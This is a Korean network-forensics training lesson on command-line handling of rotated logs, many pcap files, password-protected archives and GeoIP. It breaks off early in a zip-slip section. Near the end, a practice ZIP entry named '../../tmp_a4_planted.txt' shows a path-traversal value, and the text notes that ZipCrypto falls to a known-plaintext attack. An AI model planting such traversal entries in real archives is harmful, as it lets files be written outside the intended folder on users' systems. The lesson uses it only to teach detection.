---
title: "1.14강 — 작업 환경 팁: 압축 로그, 많은 파일, 암호 압축, GeoIP, CyberChef"
tags:
  - training
  - network-forensics
  - command-line
  - geoip
  - cyberchef
---

# 1.14강 — 작업 환경 팁: 압축 로그, 많은 파일, 암호 압축, GeoIP, CyberChef { #working-environment-tips }

!!! abstract "이번 회차의 범위"
    - 돌아간(rotate) 로그와 `.gz`로 압축된 로그를 **풀지 않고 검색**하고(`zgrep`), **시간 순서대로** 이어 읽는다(`zcat -f`, 파일 순서 정하기)
    - 파일이 수십, 수백 개일 때: `for` 반복문, `find`와 `xargs`, 그리고 **이름에 빈칸이 있을 때의 함정**
    - [주의] 시간으로 쪼갠 pcap은 TCP 세션을 자른다: 파일마다 따로 분석하면 내려받은 파일이 **조각으로만** 나온다(직접 시험)
    - 암호 걸린 압축 파일: 풀기 전에 **목록부터**, ZIP의 두 가지 암호화(ZipCrypto, AES), 7z의 머리글 암호화, 경로가 폴더 밖으로 나가는 항목(zip-slip)
    - GeoIP 데이터베이스 준비: 계정과 `geoipupdate`, tshark와 Elasticsearch에 연결하기, 그리고 위치 정보를 **어디까지 믿을 수 있는지**
    - CyberChef로 인코딩 겹을 하나씩 벗기는 방법과, 민감한 자료를 다룰 때의 주의

!!! note "실습 환경과 표기"
    **(직접 실행 결과)**&#8203;는 이 작업 환경(Ubuntu 24.04)의 GNU gzip 1.12, GNU grep 3.11, GNU findutils 4.9.0, bash 5.2, tshark·mergecap·capinfos 4.2.2, 7-Zip 23.01, Info-ZIP UnZip 6.00·Zip 3.0, libmaxminddb의 `mmdblookup` 1.9.1, Elasticsearch 9.4.3(Docker)으로 2026-12-09에 얻었습니다. 프록시 로그는 Squid 기본 형식을 흉내 내 **직접 만든** 연습용 로그이고, pcap은 [2.4강](../part-2/lab-http-profiling.md)에서 만든 연습용 `extra.pcap`을 나눈 것입니다. GeoIP 데이터베이스는 **문서용 주소 범위만 담은 연습용 파일**을 직접 만들었고, 그 안의 나라·도시 이름은 지어낸 것입니다. 사례 전체가 **(가상 사례)**&#8203;입니다. CyberChef는 이 환경에서 실행하지 않았으므로 **레시피(방법)만** 설명하고, 같은 일을 하는 명령줄 도구의 결과를 **(직접 실행 결과)**&#8203;로 보여 줍니다.

## 1. 기법보다 먼저 막히는 곳 { #why-tips }

**(가상 사례)** 사건 자료가 한꺼번에 도착했습니다. 프록시 서버의 로그 묶음(`access.log`, `access.log.1`, `access.log.2.gz` …), 센서가 시간 단위로 잘라 저장한 pcap 여러 개, 단말 팀이 `infected`라는 암호를 걸어 보낸 ZIP 파일 하나(의심 파일 표본), 그리고 위협 정보 팀이 준 IP 목록입니다.

1~13강에서 배운 분석 기법은 다 준비돼 있어요. 그런데 실제로는 첫 30분을 **"이걸 어떻게 열지, 어떻게 한꺼번에 돌리지"**&#8203;에 씁니다. 이번 회차는 그 30분을 줄이는 도구 모음이에요.

먼저 질문 하나. 도구 사용법을 조금 틀리면 무엇이 가장 위험할까요? 오류가 나서 멈추는 것일까요?

멈추는 건 오히려 괜찮습니다. 틀린 걸 바로 알 수 있으니까요. 정말 위험한 건 **조용한 실패(silent failure)**, 즉 도구가 오류 없이 **일부만 보고 "0건"이라고 답하는 경우**예요. 이번 회차의 예제는 거의 다 이 모양입니다. `grep`이 압축 파일 안을 못 보고 0을 내고, 반복문이 파일 이름을 잘못 쪼개고도 0을 내고, GeoIP 데이터베이스가 없는 tshark가 필터에 0을 냅니다. 그래서 이번 회차를 관통하는 습관은 하나예요. **결과마다 "무엇을, 몇 개 보고 나온 숫자인지"를 함께 적는다.**

**그림 1. 사건 자료가 도착했을 때의 첫 30분**

```mermaid
flowchart TD
    A["자료 도착"] --> H["받은 그대로 해시 기록"]
    H --> L["압축·회전된 로그<br/>zgrep · zcat -f · 순서 정하기"]
    H --> P["여러 개의 pcap<br/>find · xargs · mergecap"]
    H --> Z["암호 걸린 압축<br/>목록 → 빈 폴더 → 해시"]
    H --> I["IP 목록<br/>GeoIP 보강 · 판 정보 기록"]
    H --> E["인코딩된 문자열<br/>CyberChef · 명령줄"]
    L --> R["결과 + 본 범위<br/>파일 수 · 줄 수 · 도구 판"]
    P --> R
    Z --> R
    I --> R
    E --> R
```

**무엇을 봐야 하는지:** 모든 갈래가 "받은 그대로 해시 기록"에서 시작해 "결과 + 본 범위"로 끝난다는 점이에요. 가운데 도구는 자료마다 다르지만 앞뒤의 두 단계는 언제나 같습니다. 원본을 건드리기 전에 해시를 남기고(1.11강), 결과를 적을 때는 그 결과가 **무엇을 얼마나 보고 나온 것인지**를 함께 적어요.

## 2. 돌아간 로그: 풀지 않고 찾기 { #rotated-logs }

### 2.1 로그 회전이란 { #log-rotation }

로그 파일은 계속 커지니까, 대부분의 서버는 정해진 주기(하루, 일주일)마다 **로그를 돌립니다(log rotation)**. 리눅스에서는 보통 `logrotate`가 이 일을 해요. 지금 쓰던 `access.log`의 이름을 `access.log.1`로 바꾸고 새 `access.log`를 시작하며, 더 오래된 것은 `.2.gz`, `.3.gz`처럼 번호를 하나씩 올리면서 압축합니다. 설정에 `delaycompress`가 있으면 **바로 전 파일(`.1`)은 압축하지 않고** 남겨 둬요. 프로그램이 그 파일을 아직 열고 있을 수 있어서입니다.

비유하면 **일기장**이에요. 한 권을 다 쓰면 새 권을 펴고, 바로 전 권은 책상 위에 두고(`.1`), 그보다 오래된 것은 끈으로 묶어 상자에 넣습니다(`.gz`). 비유가 안 맞는 곳: 일기장은 상자에 계속 쌓이지만, 로그 회전은 설정의 `rotate` 숫자를 넘으면 **가장 오래된 것을 지웁니다.** 그래서 "로그가 며칠 치 남아 있나"는 서버 설정이 정하고, 그 설정 파일 자체가 증거가 돼요([2.4강 2.1절](../part-2/lab-http-profiling.md#evidence-collection)).

**(가상 사례)** [2.4강 7.1절](../part-2/lab-http-profiling.md#older-evidence)에서 더 이른 기간의 프록시 로그를 요청했던 그 사건입니다(이 회차만으로도 따라 할 수 있어요). 담당자가 백업 서버에 남아 있던 다섯 파일을 보내 왔습니다.

```bash
ls -l
```

**(직접 실행 결과)**

```text
total 644
-rw-r--r-- 1 root root 254258 Oct 21 23:59 access.log
-rw-r--r-- 1 root root 265519 Oct 20 23:59 access.log.1
-rw-r--r-- 1 root root  42386 Oct 19 23:59 access.log.2.gz
-rw-r--r-- 1 root root  41044 Oct 18 23:59 access.log.3.gz
-rw-r--r-- 1 root root  42756 Oct 17 23:59 access.log.4.gz
```

`.1`은 압축되지 않았고(`delaycompress`), `.2.gz`부터 압축돼 크기가 6분의 1쯤으로 줄었습니다. 파일마다 하루 치예요. 요청한 기간은 10-12부터였는데 10-17부터만 왔다는 점도 지금 적어 둡니다. 그 앞은 회전으로 이미 지워졌을 수 있고, 그렇다면 "10-12~10-16에는 요청이 없었다"가 아니라 "**그 기간은 볼 수 없었다**"가 돼요.

### 2.2 grep은 .gz 안을 보지 못한다 { #grep-vs-zgrep }

찾고 싶은 것은 의심 설치 파일 이름 `pdfmerge`가 들어간 요청입니다. 가장 먼저 떠오르는 명령은 이거죠.

```bash
grep -c pdfmerge access.log*
```

- `grep -c 찾을말 파일들`: 파일마다 찾을 말이 들어 있는 **줄 수**를 셉니다.
- `access.log*`: `access.log`로 시작하는 모든 파일. 셸이 이름을 펼쳐서 넘겨 줘요.

**(직접 실행 결과)**

```text
access.log:0
access.log.1:0
access.log.2.gz:0
access.log.3.gz:0
access.log.4.gz:0
```

다섯 파일 모두 0이고, 종료 코드도 1(찾지 못함)입니다. 그럼 "닷새 동안 `pdfmerge` 요청은 없었다"고 보고해도 될까요?

안 됩니다. `grep`은 `.gz` 파일의 **압축된 바이트**를 그대로 읽어요. 압축된 상태에서는 `pdfmerge`라는 글자가 그대로 들어 있지 않으니 못 찾는 게 당연하고, 오류도 경고도 없습니다. 1절에서 말한 조용한 실패예요. 압축 파일 안을 찾을 때는 `zgrep`을 씁니다.

```bash
zgrep -c pdfmerge access.log*
```

- `zgrep`: gzip에 함께 들어 있는 스크립트로, 파일이 gzip이면 풀어 가며 `grep`에 넘기고 압축되지 않은 파일은 그대로 넘깁니다. 그래서 `.1`과 `.gz`가 섞여 있어도 한 번에 돼요.
- 옵션은 `grep`과 같습니다(`-c`, `-h`, `-i`, `-E` …).

**(직접 실행 결과)**

```text
access.log:0
access.log.1:0
access.log.2.gz:1
access.log.3.gz:0
access.log.4.gz:0
```

`.2.gz`, 즉 10-19 파일에 한 줄이 있습니다. 그 줄을 봅시다.

```bash
zgrep -h pdfmerge access.log*
date -u -d @1792371911.482 '+%F %T UTC'
```

- `-h`: 줄 앞에 파일 이름을 붙이지 않습니다. 결과를 다른 도구로 넘길 때 편해요.
- `date -u -d @유닉스시간`: 첫 칸의 유닉스 시간(1.3강)을 UTC 날짜로 바꿉니다.

**(직접 실행 결과)**

```text
1792371911.482    365 10.10.6.14 TCP_MISS/200 184320 GET http://tools.example/dl/pdfmerge_setup_2.1.exe - HIER_DIRECT/203.0.113.38 application/octet-stream
2026-10-19 01:05:11 UTC
```

**해석:** ① 관찰한 사실: 10-19 01:05:11 UTC에 `10.10.6.14`가 `tools.example`에서 `pdfmerge_setup_2.1.exe`를 받았고, 응답은 200, 크기는 184,320바이트였다. 이 사실은 `grep`으로는 보이지 않고 `zgrep`으로만 보였다. ② 가설: 단말에 남은 "10-19에 만든 설치 파일"이 이 요청으로 내려받은 것이다. ③ 추가 증거가 필요한 결론: 크기가 같다는 것만으로 같은 파일이라고 할 수는 없어요. 그 시각 그 주소를 쓴 PC(DHCP 기록), 단말 파일의 해시와 [2.4강 7.2절](../part-2/lab-http-profiling.md#extract-and-hash)에서 꺼낸 파일의 해시 비교가 더 필요합니다.

!!! tip "다른 압축 형식"
    `.xz`는 `xzgrep`·`xzcat`, `.bz2`는 `bzgrep`·`bzcat`, `.zst`는 `zstdgrep`·`zstdcat`이 같은 일을 합니다(해당 패키지가 깔려 있어야 해요). 형식이 섞여 있다면 `file access.log*`로 먼저 확인하세요. 이름 끝이 `.gz`가 아닌데 실제로는 압축된 파일도 있습니다.

### 2.3 이어 읽기: zcat -f와 시간 순서 { #zcat-order }

이번에는 닷새 치를 **한 줄기로 이어서** 다른 도구(awk, 2.4강의 통합 로그)에 넘기고 싶습니다. `zcat`은 gzip을 풀어 화면으로 내보내는 명령이에요.

```bash
zcat access.log* | wc -l
```

**(직접 실행 결과)** (오류 부분만)

```text
gzip: access.log: not in gzip format
```

압축되지 않은 `access.log`와 `access.log.1`에서 멈칫합니다. 이때 `-f`(force)를 붙이면 gzip이 아닌 파일은 **그대로 통과**시켜요.

```bash
zcat -f access.log* | wc -l
```

**(직접 실행 결과)**

```text
10868
```

닷새 치 10,868줄입니다. 그런데 이 줄들은 **시간 순서**일까요? 셸이 `access.log*`를 펼치는 순서는 **이름의 가나다(사전) 순서**예요. `access.log`, `access.log.1`, `access.log.2.gz` … 순서로, 가장 **새 파일이 맨 앞**에 오고 날짜가 거꾸로 갑니다. 시간이 뒤로 가는 지점을 세어 보면 바로 보여요.

```bash
zcat -f access.log* | awk '$1 < prev {n++} {prev=$1} END {print n+0}'
```

- `$1 < prev {n++}`: 이번 줄의 시간(첫 칸)이 바로 앞 줄보다 작으면, 즉 시간이 거꾸로 가면 하나 셉니다.
- `{prev=$1}`: 이번 줄의 시간을 기억해 둡니다.
- `END {print n+0}`: 다 읽은 뒤 센 값을 찍어요. `+0`은 한 번도 안 셌을 때 빈칸 대신 0을 찍게 합니다.

**(직접 실행 결과)**

```text
4
```

파일 경계 네 곳에서 시간이 거꾸로 갑니다. 파일을 **오래된 것부터** 넘기려면 수정 시각 순서로 정렬하면 돼요.

```bash
ls -tr access.log*
zcat -f $(ls -tr access.log*) | awk '$1 < prev {n++} {prev=$1} END {print n+0}'
```

- `ls -t`: 수정 시각이 새로운 것부터, `-r`: 그 순서를 뒤집어 **오래된 것부터**.

**(직접 실행 결과)**

```text
access.log.4.gz
access.log.3.gz
access.log.2.gz
access.log.1
access.log
0
```

이제 0이에요. 하지만 여기에 조건 하나를 붙여 봅시다. 증거를 복사하는 과정에서 **수정 시각이 바뀌었다면**(예: `cp`를 `-p` 없이 썼거나, 압축해서 메일로 받았거나) `ls -tr`은 어떻게 될까요?

복사한 시각으로 전부 비슷해져서 순서가 엉망이 될 수 있습니다. 그래서 두 가지 다른 방법을 알아 두면 좋아요. 첫째, **이름의 번호**로 정렬하는 `ls -rv`입니다. `-v`는 이름 안의 숫자를 숫자로 비교하고(`.10`이 `.9` 뒤에 오도록), `-r`로 뒤집으면 큰 번호(오래된 것)부터 나와요. 이 묶음에서는 `ls -tr`과 같은 순서가 나왔습니다. 둘째, 가장 확실한 방법은 **파일 안의 첫 줄과 끝 줄 시각**을 직접 보는 거예요.

```bash
for f in $(ls -rv access.log*); do
  printf '%s\t' "$f"
  zcat -f "$f" | awk 'NR==1{a=$1} END{printf "%s ~ %s\n", strftime("%F %T",a,1), strftime("%F %T",$1,1)}'
done
```

- `NR==1{a=$1}`: 첫 줄의 시간을 `a`에 기억합니다.
- `END{…}`: 마지막 줄을 읽은 뒤, 첫 줄과 마지막 줄의 시간을 UTC 날짜로 찍어요. `strftime`의 세 번째 인자 `1`이 UTC를 뜻합니다(GNU awk 기능).
- 이 반복문의 `$(ls …)`는 3.1절에서 볼 빈칸 함정이 있지만, 로그 회전 파일 이름에는 빈칸이 없어서 여기서는 괜찮아요.

**(직접 실행 결과)**

```text
access.log.4.gz	2026-10-17 00:00:00 ~ 2026-10-17 23:58:34
access.log.3.gz	2026-10-18 00:00:00 ~ 2026-10-18 23:59:09
access.log.2.gz	2026-10-19 00:00:00 ~ 2026-10-19 23:59:47
access.log.1	2026-10-20 00:00:00 ~ 2026-10-20 23:59:58
access.log	2026-10-21 00:00:00 ~ 2026-10-21 23:59:58
```

이 표는 보고서에 그대로 붙일 만해요. **"우리가 본 증거 기간은 10-17 00:00부터 10-21 23:59까지, 빈 날 없이 이어진다"**&#8203;는 것을 보여 주니까요. 날짜 사이에 구멍이 있다면 이 표에서 바로 드러납니다.

!!! warning "[주의] 압축 파일의 해시는 내용의 해시가 아니다"
    gzip 파일의 머리말에는 압축한 시각 같은 정보가 들어갈 수 있어서, **같은 로그를 다시 압축하면 해시가 달라질 수 있어요.** 받은 파일의 무결성은 받은 그대로의 해시(`sha256sum access.log*`)로 기록하고, 두 사본의 **내용**이 같은지 비교할 때는 `zcat -f 파일 | sha256sum`처럼 풀린 내용의 해시를 비교하세요.

## 3. 파일이 많을 때: 반복문, find, xargs { #many-files }

### 3.1 for 반복문의 빈칸 함정 { #for-loop-spaces }

**(가상 사례)** 센서가 pcap을 시간 단위로 잘라 저장했고, 누군가 그중 하나를 손으로 복사하며 `night shift copy.pcap`이라는 이름을 붙였습니다. 다섯 파일 각각에 HTTP 요청이 몇 개씩 있는지 세고 싶어요. 인터넷에서 흔히 보는 모양으로 반복문을 짜 봅니다.

```bash
for f in $(ls *.pcap); do
  printf '%s: ' "$f"
  tshark -r "$f" -Y http.request 2>/dev/null | wc -l
done
```

- `$(ls *.pcap)`: `ls`의 출력을 **글자열 하나**로 받아 반복문에 넘깁니다.
- `tshark -r "$f" -Y http.request`: 파일을 읽어 HTTP 요청 패킷만 보여 주고, `wc -l`로 줄 수를 셉니다.
- `2>/dev/null`: tshark의 안내·오류 메시지를 버립니다. 화면을 깔끔하게 하려고 흔히 붙이지만, 이번에는 이게 화근이에요.

**(직접 실행 결과)**

```text
cap_00000_20261102020000.pcap: 17
cap_00001_20261102030001.pcap: 18
cap_00002_20261102101215.pcap: 2
cap_00003_20261102104011.pcap: 0
night: 0
shift: 0
copy.pcap: 0
```

파일은 다섯 개인데 줄은 일곱 개입니다. 왜 그럴까요?

셸은 `$(…)`로 받은 글자열을 **빈칸에서 잘라** 낱말 목록으로 만들어요(단어 분리, word splitting). 그래서 `night shift copy.pcap`이 `night`, `shift`, `copy.pcap` 세 개가 됐고, tshark는 그런 파일이 없다는 오류를 냈지만 `2>/dev/null`이 그 오류를 버렸습니다. 남은 건 **0이 세 줄**이에요. 표만 보면 "그 시간대에는 요청이 없었다"처럼 읽힙니다.

비유하면 **출석부를 띄어쓰기로 나눠 부르는 것**이에요. "night shift copy" 한 사람을 "night", "shift", "copy" 세 사람으로 부른 셈이죠. 비유가 안 맞는 곳: 교실에서는 "그런 사람 없어요"라는 대답이 들리지만, 반복문은 대답(오류)을 버리도록 짜여 있으면 아무 말 없이 0을 적고 넘어갑니다.

고치는 방법은 단순해요. `ls`의 출력을 받지 말고 **셸의 와일드카드를 직접** 쓰고, 변수는 **항상 따옴표로** 감쌉니다.

```bash
for f in *.pcap; do
  printf '%s: ' "$f"
  tshark -r "$f" -Y http.request 2>/dev/null | wc -l
done
```

- `for f in *.pcap`: 셸이 파일 이름을 **하나씩 통째로** 넘겨요. 빈칸이 있어도 잘리지 않습니다.
- `"$f"`: 따옴표가 없으면 여기서 다시 잘려요. 변수에는 습관적으로 따옴표를 붙입니다.

**(직접 실행 결과)**

```text
cap_00000_20261102020000.pcap: 17
cap_00001_20261102030001.pcap: 18
cap_00002_20261102101215.pcap: 2
cap_00003_20261102104011.pcap: 0
night shift copy.pcap: 0
```

다섯 줄이고, 합은 37로 원래 파일(2.4강)의 요청 수와 같습니다. 이렇게 **합계를 원본과 맞춰 보는 것**이 조용한 실패를 잡는 가장 싼 방법이에요. 그리고 `2>/dev/null`은 결과를 확인한 다음에 붙이세요. 처음 돌릴 때는 오류를 보는 게 낫습니다.

### 3.2 find와 xargs로 여러 개를 한꺼번에 { #find-xargs }

파일이 하위 폴더 여러 곳에 흩어져 있거나 수백 개라면 `find`로 찾아 `xargs`로 넘기는 방식이 편합니다. 여기서도 빈칸은 조심해야 해요.

```bash
find . -name '*.pcap' -print0 \
  | xargs -0 -n1 -P4 sh -c 'printf "%s\t%s\n" "$1" "$(tshark -r "$1" -Y http.request 2>/dev/null | wc -l)"' _
```

한 줄씩 볼게요.

- `find . -name '*.pcap'`: 지금 폴더와 그 아래에서 이름이 `.pcap`으로 끝나는 파일을 찾습니다. `'*.pcap'`에 따옴표를 붙여야 셸이 먼저 펼치지 않고 `find`에 그대로 넘겨요.
- `-print0`: 찾은 이름 사이를 줄바꿈 대신 **널 문자(0바이트)**&#8203;로 구분합니다. 파일 이름에는 빈칸이나 줄바꿈까지 들어갈 수 있지만, 널 문자는 들어갈 수 없어요.
- `xargs -0`: 입력을 널 문자로 나눠 읽습니다. `-print0`과 짝이에요.
- `-n1`: 명령 한 번에 파일 하나씩 넘깁니다.
- `-P4`: 동시에 네 개씩 돌립니다. 큰 pcap 수백 개라면 시간이 크게 줄어요.
- `sh -c '…' _`: 작은 셸 스크립트를 실행합니다. 넘어온 파일 이름은 `$1`로 받아요. 맨 끝의 `_`는 `$0` 자리를 채우는 자리표시자입니다.

**(직접 실행 결과)**

```text
./cap_00002_20261102101215.pcap	2
./cap_00001_20261102030001.pcap	18
./night shift copy.pcap	0
./cap_00000_20261102020000.pcap	17
./cap_00003_20261102104011.pcap	0
```

빈칸 있는 이름도 제대로 처리됐지만, **순서가 뒤섞였어요.** `-P4`로 동시에 돌리면 먼저 끝난 것부터 찍히기 때문입니다. 그래서 병렬로 돌릴 때는 결과 줄마다 **파일 이름을 꼭 함께** 찍고, 필요하면 마지막에 `sort`로 정렬해요.

### 3.3 [주의] 쪼갠 pcap에서는 세션이 잘린다 { #split-sessions }

3.1절의 표에서 `cap_00003`과 `night shift copy.pcap`은 요청이 0이었습니다. 그런데 이 두 파일은 비어 있지 않아요. 각각 60개, 22개의 패킷이 있습니다. 무엇이 들어 있을까요?

```bash
capinfos -c -a -e cap_00002_20261102101215.pcap cap_00003_20261102104011.pcap "night shift copy.pcap"
```

- `capinfos`: pcap의 요약 정보를 보여 주는 Wireshark 도구. `-c` 패킷 수, `-a` 첫 패킷 시각, `-e` 마지막 패킷 시각.

**(직접 실행 결과)** (해당 줄만)

```text
File name:           cap_00002_20261102101215.pcap
Number of packets:   60
First packet time:   2026-11-02 10:12:15.911735
Last packet time:    2026-11-02 10:40:11.764803
File name:           cap_00003_20261102104011.pcap
Number of packets:   60
First packet time:   2026-11-02 10:40:11.765203
Last packet time:    2026-11-02 10:40:11.788807
File name:           night shift copy.pcap
Number of packets:   22
First packet time:   2026-11-02 10:40:11.789207
Last packet time:    2026-11-02 10:40:16.809208
```

`cap_00002`의 **마지막 패킷**이 10:40:11.764, 바로 설치 파일 내려받기 요청 시각입니다(2.4강). 그 응답, 즉 184,320바이트짜리 파일 본문은 다음 두 파일에 걸쳐 있어요. 파일마다 따로 객체를 꺼내면 어떻게 될까요?

```bash
for f in *.pcap; do
  d="exp_$(basename "$f" .pcap | tr ' ' _)"
  mkdir -p "$d"
  tshark -r "$f" --export-objects "http,$d" >/dev/null 2>&1
done
```

- `basename "$f" .pcap`: 이름에서 `.pcap`을 뗍니다. `tr ' ' _`로 빈칸을 밑줄로 바꿔 폴더 이름을 만들어요.
- `--export-objects "http,폴더"`: HTTP로 오간 본문을 파일로 꺼냅니다(1.13강).

**(직접 실행 결과)** (요약)

| 파일 | 꺼낸 것 |
| --- | --- |
| `cap_00002…` | `pdfmerge` (53바이트, 앞선 HTML 페이지) |
| `cap_00003…` | `object6`, `object10` … 이름 없는 조각 26개, 합 37,648바이트 |
| `night shift copy.pcap` | 이름 없는 조각 6개, 합 7,913바이트 |

설치 파일은 **어디에서도 나오지 않았고**, 대신 `object번호`라는 의미 없는 이름의 조각들이 생겼습니다. 조각을 다 더해도 184,320바이트에 한참 못 미쳐요. 요청은 한 파일에, 응답의 시작과 끝은 다른 두 파일에 있으니 **어느 파일에서도 HTTP 응답 하나가 완성되지 않은** 거예요(`cap_00003`에서 `-Y http.response`로 세면 0입니다).

비유하면 **긴 편지를 쪽마다 다른 봉투에 넣어 보낸 것**이에요. 봉투 하나만 열면 앞뒤가 끊긴 문장만 보입니다. 비유가 안 맞는 곳: 편지는 쪽 번호를 보고 사람이 맞출 수 있지만, 도구는 TCP 순서 번호로 맞추려 해도 **같은 입력 안에** 모든 조각이 있어야 합니다.

그래서 세션 단위 분석(본문 꺼내기, 스트림 따라가기)은 **먼저 합친 뒤** 합니다.

```bash
mergecap -w merged.pcap *.pcap
tshark -r merged.pcap -Y http.request 2>/dev/null | wc -l
mkdir -p exp_merged && tshark -r merged.pcap --export-objects http,exp_merged >/dev/null 2>&1
sha256sum exp_merged/pdfmerge_setup_2.1.exe
```

- `mergecap -w 결과 입력들`: 여러 pcap을 하나로 합칩니다. 기본 동작은 **패킷 시각 순서로 끼워 맞추기**예요(`-a`를 주면 순서 없이 이어 붙이기만 합니다). 따옴표 없는 `*.pcap`도 여기서는 괜찮아요. 셸이 이름을 통째로 넘기니까요.

**(직접 실행 결과)**

```text
37
bb8b38e01ca749210db6a5f61cefe55859ba4b63a6d44766e1d7523e78d6e273  exp_merged/pdfmerge_setup_2.1.exe
```

요청 37개, 그리고 설치 파일이 2.4강 7.2절과 **같은 해시**로 나왔습니다.

**해석:** ① 관찰한 사실: 쪼갠 파일 각각에서는 설치 파일이 나오지 않았고, 합친 파일에서는 나왔다. ② 가설로 오해하기 쉬운 것: "센서가 그 파일을 수집하지 못했다". 실제로는 수집은 됐는데 **분석 단위가 세션보다 작았던** 거예요. ③ 실무 원칙: 패킷 단위 집계(요청 수 세기 등)는 파일마다 해도 되지만, 세션 단위 작업은 관심 있는 시간대의 파일을 `mergecap`으로 합친 뒤에 합니다. 합치기 전에 경계 앞뒤 파일까지 넉넉히 포함하세요. 하루 치가 너무 크다면 먼저 각 파일에서 관심 있는 호스트만 BPF로 걸러(`tcpdump -r 입력 -w 출력 'host 10.10.6.14'`, 1.7강) 작은 파일들을 만든 뒤 합치는 방법도 있습니다.

## 4. 암호 걸린 압축 파일 { #encrypted-archives }

### 4.1 왜 암호를 걸어 보내나 { #why-password }

의심 파일 표본을 주고받을 때는 `infected`처럼 **널리 알려진 암호**를 걸어 압축하는 관례가 있어요. 비밀을 지키려는 게 아닙니다. 메일 서버나 백신이 파일을 지우지 않게 하고, 받는 사람이 **실수로 더블클릭해 실행하는 일**을 막으려는 거예요. 그러니 이 암호는 자물쇠라기보다 **"취급 주의" 스티커**에 가깝습니다.

받은 압축 파일을 다루는 순서는 언제나 같아요. **① 받은 그대로 해시 → ② 풀기 전에 목록 보기 → ③ 새 빈 폴더에 풀기 → ④ 푼 파일 해시.** 그리고 의심 파일은 분석용 격리 환경에서만 다룹니다(1.5강 7.4절).

### 4.2 풀기 전에 목록부터: 7z l -slt { #list-first }

```bash
7z l -slt sample_zipcrypto.zip
```

- `7z l`: 압축 파일의 목록(list)을 보여 줍니다. 풀지 않아요.
- `-slt`: 항목마다 **기술 정보를 자세히** 보여 줍니다.

**(직접 실행 결과)** (항목 부분만)

```text
Path = sample.bin
Size = 184320
Packed Size = 184362
Modified = 2026-12-09 13:57:01
Encrypted = +
CRC = C9E91A3D
Method = ZipCrypto Deflate
Host OS = Unix
```

암호를 넣지 않았는데도 꽤 많은 것이 보여요. 파일 이름, 원래 크기, 수정 시각, 그리고 **CRC**(풀린 내용으로 계산한 32비트 검사 값)까지요. ZIP은 파일 내용만 암호화하고 **목록(중앙 디렉터리)은 평문**으로 두기 때문입니다. 1.13강의 카빙처럼 네트워크에서 꺼낸 ZIP이라면, 암호를 몰라도 **안에 어떤 이름의 파일이 몇 바이트로 들어 있었는지**는 말할 수 있다는 뜻이에요.

`Method`를 꼭 보세요. `ZipCrypto`는 ZIP의 **옛 암호화 방식**이고, 이름만 같은 다른 방식이 있습니다.

### 4.3 ZipCrypto와 AES: unzip이 못 푸는 이유 { #zipcrypto-vs-aes }

같은 파일을 AES로 암호화한 ZIP의 목록입니다.

```bash
7z l -slt sample_aes.zip | grep -E '^(Path|Encrypted|Method|CRC|Size) ='
```

**(직접 실행 결과)**

```text
Path = sample_aes.zip
Path = sample.bin
Size = 184320
Encrypted = +
CRC = 
Method = AES-256 Store
```

첫 `Path`는 압축 파일 자기 자신이고, 둘째부터가 항목이에요. 이번에는 `CRC`가 **비어** 있습니다. AES 방식의 한 형태는 내용 추측의 실마리가 될 수 있는 CRC를 아예 기록하지 않거든요. 이 파일을 리눅스에 기본으로 있는 `unzip`으로 풀어 보면:

```bash
unzip -P infected -d t1 sample_aes.zip
```

- `-P 암호`: 암호를 명령줄로 줍니다. 명령 기록(history)에 남으니 진짜 비밀 암호에는 쓰지 마세요. 관례적인 `infected` 정도에만 씁니다.
- `-d t1`: `t1` 폴더에 풉니다.

**(직접 실행 결과)**

```text
Archive:  sample_aes.zip
   skipping: sample.bin              need PK compat. v5.1 (can do v4.6)
```

종료 코드는 81(지원하지 않는 암호화 등으로 건너뜀)입니다. "PK compat. v5.1이 필요한데 나는 v4.6까지만 된다"는 말은, 이 `unzip`(6.00)이 **AES 방식을 모른다**는 뜻이에요. 암호가 틀린 게 아닙니다. 7-Zip으로 풀면 됩니다.

```bash
7z x -pinfected -ot2 sample_aes.zip
sha256sum t2/sample.bin
```

- `7z x`: 폴더 구조를 유지하며 풉니다. `-p암호`, `-o폴더`는 **띄어 쓰지 않고** 붙여요.

**(직접 실행 결과)** (줄임)

```text
Everything is Ok
bb8b38e01ca749210db6a5f61cefe55859ba4b63a6d44766e1d7523e78d6e273  t2/sample.bin
```

!!! warning "[주의] ZipCrypto는 '취급 주의 스티커'까지만"
    ZipCrypto에는 **알려진 평문 공격(known-plaintext attack)**&#8203;이 공개 연구로 오래전부터 알려져 있어서, 안에 든 파일의 일부 내용을 알면 암호 없이 풀 수 있습니다. 표본 전달용 관례로는 괜찮지만, 진짜 민감한 증거를 ZIP으로 보낼 때는 **AES 방식**을 쓰거나 다른 암호화 도구를 쓰고, 암호는 다른 경로로 전합니다.

### 4.4 7z의 머리글 암호화 { #header-encryption }

7z 형식은 **목록까지 암호화**하는 선택(`-mhe=on`, header encryption)이 있어요.

```bash
7z l sample_hidden.7z
7z l -pwrong sample_hidden.7z
7z l -pinfected sample_hidden.7z
```

**(직접 실행 결과)** (요약)

```text
# 암호 없이: 목록을 보기 전에 "Enter password (will not be echoed):" 하고 묻는다
# 틀린 암호:
ERRORS:
Headers Error
# 맞는 암호:
2026-12-09 13:57:01 ....A       184320       184336  sample.bin
```

암호 없이는 **파일 이름조차** 볼 수 없고, 틀린 암호에는 "머리글 오류"만 납니다. 같은 파일을 머리글 암호화 없이(`-mhe=off`) 만들면 암호 없이도 `sample.bin` 목록이 보였어요.

이 차이가 조사에서 왜 중요할까요? **(가상 사례)** 1.13강처럼 평문 업로드에서 압축 파일을 카빙했는데 그게 머리글까지 암호화된 7z라면, 우리가 말할 수 있는 건 크기와 시각, 그리고 "머리글 암호화를 썼다"는 사실뿐입니다. ① 관찰한 사실: 그 시각에 그 크기의 7z가 올라갔고, 목록까지 암호화돼 있다. ② 가설: 내용을 숨기려는 의도가 있었다(일반 사용자가 이 선택을 일부러 켜는 경우는 드물어요). ③ 추가 증거가 필요한 결론: **무엇이** 나갔는지는 단말에서 압축을 만든 흔적(명령 기록, 원본 파일, 7-Zip 실행 기록)이나 암호를 찾아야 말할 수 있어요. 네트워크만으로는 "무언가 암호화된 묶음이 나갔다"까지입니다.

### 4.5 zip-slip: 폴더 밖으로 나가려는 항목 { #zip-slip }

압축 파일 안의 항목 이름은 만든 사람이 마음대로 정할 수 있어요. 이름이 `../../`로 시작하거나 `/`로 시작하는 절대 경로라면, 순진한 압축 풀기 프로그램은 **지정한 폴더 밖**에 파일을 쓸 수 있습니다. 이 문제는 2018년에 많은 라이브러리에서 한꺼번에 보고되면서 **zip-slip**이라는 이름이 붙었어요.

연습용으로 `../../tmp_a4_planted.txt`라는 항목을 넣은 ZIP을 만들었습니다. 먼저 목록에서 수상한 이름을 거릅니다.

```bash
